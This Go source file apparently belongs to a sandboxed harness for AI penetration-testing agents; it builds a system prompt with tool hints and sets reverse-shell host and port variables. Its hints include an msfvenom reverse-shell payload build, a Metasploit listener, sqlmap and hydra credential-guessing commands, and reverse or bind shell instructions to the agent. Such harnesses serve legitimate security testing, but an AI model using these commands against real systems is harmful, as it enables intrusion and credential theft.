package pi

import (
	"fmt"
	"hash/fnv"
	"net"
	"strconv"
	"strings"
	"time"
)

// localAddressFor returns the source address this host would use to reach the
// first target address. A UDP "connection" sends no packet, so this is a pure
// routing lookup: it answers "which of my interfaces can the target see",
// which is exactly what a payload needs and what 127.0.0.1 gets wrong.
func localAddressFor(addresses []string) string {
	for _, address := range addresses {
		host, port, err := net.SplitHostPort(address)
		if err != nil {
			host, port = address, "9"
		}
		// A short timeout keeps a name that does not resolve from stalling the
		// session start: the lookup is a convenience, not a dependency.
		conn, err := net.DialTimeout("udp", net.JoinHostPort(host, port), 300*time.Millisecond)
		if err != nil {
			continue
		}
		local, ok := conn.LocalAddr().(*net.UDPAddr)
		_ = conn.Close()
		if ok && local.IP != nil && !local.IP.IsLoopback() && !local.IP.IsUnspecified() {
			return local.IP.String()
		}
	}
	return ""
}

// hasKnowledgeTool reports whether the image ships something worth looking a
// vulnerability up in. Telling an image without one to "look it up first" would
// send the agent after a command that does not exist.
func hasKnowledgeTool(toolchain []string) bool {
	for _, tool := range toolchain {
		switch strings.TrimSpace(tool) {
		case "nuclei", "searchsploit", "msfconsole", "msfvenom":
			return true
		}
	}
	return false
}

func joinInts(values []int) string {
	parts := make([]string, 0, len(values))
	for _, value := range values {
		parts = append(parts, strconv.Itoa(value))
	}
	return strings.Join(parts, ",")
}

// toolHints is deliberately short and command-shaped. A long catalogue is
// noise; what an agent needs is the one right invocation for the tool it has
// never seen, plus the location of the knowledge base.
var toolHints = map[string]string{
	"nuclei": "template-driven vulnerability scan; the set lives in " +
		"$NUCLEI_TEMPLATES (/opt/nuclei-templates). `nuclei -u URL -t /opt/nuclei-templates/http " +
		"-severity medium,high,critical -silent`. A template id is also the citation for the finding.",
	"searchsploit": "offline ExploitDB. `searchsploit <product> <version>`; `searchsploit -m <EDB-ID>` " +
		"copies the exploit into the workspace; `searchsploit --cve CVE-2021-41773` maps a CVE to exploits.",
	"msfconsole": "`msfconsole -q -x 'use multi/handler; set PAYLOAD ...; set LHOST $REVERSE_HOST; " +
		"set LPORT $REVERSE_PORT; run'` for a listener, or a module plus `set RHOSTS` for exploitation.",
	"msfvenom": "`msfvenom -p linux/x64/shell_reverse_tcp LHOST=$REVERSE_HOST LPORT=$REVERSE_PORT " +
		"-f elf -o /workspace/payload` builds the payload for the published channel.",
	"nmap":       "`nmap -sV -Pn -p- --min-rate 2000 HOST` for service and version discovery.",
	"sqlmap":     "`sqlmap -u URL --batch --level 3 --risk 2 --dbs`; start with the injection point you already proved.",
	"ffuf":       "`ffuf -u URL/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc all -fs 0`.",
	"gobuster":   "`gobuster dir -u URL -w /usr/share/wordlists/dirb/common.txt -q`.",
	"hydra":      "`hydra -l user -P /usr/share/wordlists/rockyou.txt HOST http-post-form ...` for credential guessing.",
	"playwright": "headless browser for pages that need JavaScript: `playwright screenshot --browser chromium URL out.png`.",
	"curl":       "the default for HTTP probing; prefer it over writing a client.",
}

// composeSystemPrompt appends the two facts an agent cannot discover cheaply:
// which tools are installed, and where a reverse shell lands.
func composeSystemPrompt(config Config) string {
	var out strings.Builder
	if prompt := strings.TrimSpace(config.SystemPrompt); prompt != "" {
		out.WriteString(prompt)
	}
	if len(config.Toolchain) > 0 {
		if out.Len() > 0 {
			out.WriteString("\n\n")
		}
		if hasKnowledgeTool(config.Toolchain) {
			out.WriteString("Knowledge rule: once you have a product name and a version, look it up ")
			out.WriteString("before writing an exploit yourself. A hit gives you a reusable module and a ")
			out.WriteString("citable id (EDB, CVE or template); a hand-rolled payload gives you neither.\n")
		}
		out.WriteString("Tooling installed in this image (verified, not optional):\n")
		for _, tool := range config.Toolchain {
			name := strings.TrimSpace(tool)
			if name == "" {
				continue
			}
			if hint, ok := toolHints[name]; ok {
				fmt.Fprintf(&out, "- %s: %s\n", name, hint)
				continue
			}
			fmt.Fprintf(&out, "- %s\n", name)
		}
		out.WriteString("Reach for these before writing your own scanner: a tool result is evidence, " +
			"a hand-rolled probe usually is not. Quote the exact command and its output when you " +
			"report a finding.")
	}
	if shell := config.ReverseShell; shell != nil {
		if out.Len() > 0 {
			out.WriteString("\n\n")
		}
		ports := joinInts(shell.Ports)
		if ports == "" {
			ports = "4444"
		}
		out.WriteString("Controlled channel: the sandbox publishes a port the target can reach. ")
		out.WriteString("The payload must dial $REVERSE_HOST:$REVERSE_PORT (published host port: ")
		out.WriteString(ports)
		out.WriteString("); the listener inside the sandbox binds $REVERSE_LISTEN_PORT. ")
		out.WriteString("Read them from the environment, never guess, never use localhost. ")
		out.WriteString("If a reverse connection does not arrive, test reachability first ")
		out.WriteString("(curl/nc from the target side is not available, so check the listener with ")
		out.WriteString("`ss -ltnp`) and fall back to a bind shell or a file-based channel rather than ")
		out.WriteString("retrying the same payload.")
	}
	return out.String()
}

// ReverseShellEnv is the exported view used by tests and diagnostics.
//
// Host and container ports are deliberately distinct: three executors run
// side by side on one host, and three containers cannot all bind 4444. The
// session id decides a stable host port; the listener inside the sandbox keeps
// the container port, so the payload must name the host port while the
// listener names the container port. Both are exported rather than explained.
func ReverseShellEnv(shell *ReverseShell, addresses []string, sessionID string) (map[string]string, []string, error) {
	if shell == nil {
		return nil, nil, nil
	}
	containerPorts := shell.Ports
	if len(containerPorts) == 0 {
		containerPorts = []int{4444}
	}
	hostPorts := shell.HostPorts
	if len(hostPorts) == 0 {
		hostPorts = make([]int, len(containerPorts))
		for index := range containerPorts {
			hostPorts[index] = derivedHostPort(sessionID, index)
		}
	}
	if len(hostPorts) != len(containerPorts) {
		return nil, nil, fmt.Errorf("reverse_shell: %d host ports for %d container ports", len(hostPorts), len(containerPorts))
	}
	host := shell.Host
	if host == "" {
		host = localAddressFor(addresses)
	}
	if host == "" {
		return nil, nil, fmt.Errorf("reverse_shell: cannot derive an address the target can reach")
	}
	publish := make([]string, 0, len(containerPorts))
	for index, containerPort := range containerPorts {
		if containerPort < 1 || containerPort > 65535 {
			return nil, nil, fmt.Errorf("reverse_shell: port %d is out of range", containerPort)
		}
		if hostPorts[index] < 1 || hostPorts[index] > 65535 {
			return nil, nil, fmt.Errorf("reverse_shell: host port %d is out of range", hostPorts[index])
		}
		publish = append(publish, fmt.Sprintf("%d:%d", hostPorts[index], containerPort))
	}
	env := map[string]string{
		"REVERSE_HOST": host,
		// The payload dials these; the listener binds REVERSE_LISTEN_PORT.
		"REVERSE_PORT":        strconv.Itoa(hostPorts[0]),
		"REVERSE_PORTS":       joinInts(hostPorts),
		"REVERSE_LISTEN_PORT": strconv.Itoa(containerPorts[0]),
	}
	return env, publish, nil
}

// derivedHostPort keeps concurrent sessions from colliding on the host without
// a lease file: the session id is stable for the life of the Run.
func derivedHostPort(sessionID string, index int) int {
	hash := fnv.New32a()
	_, _ = hash.Write([]byte(sessionID))
	return 41000 + int(hash.Sum32()%8000) + index
}
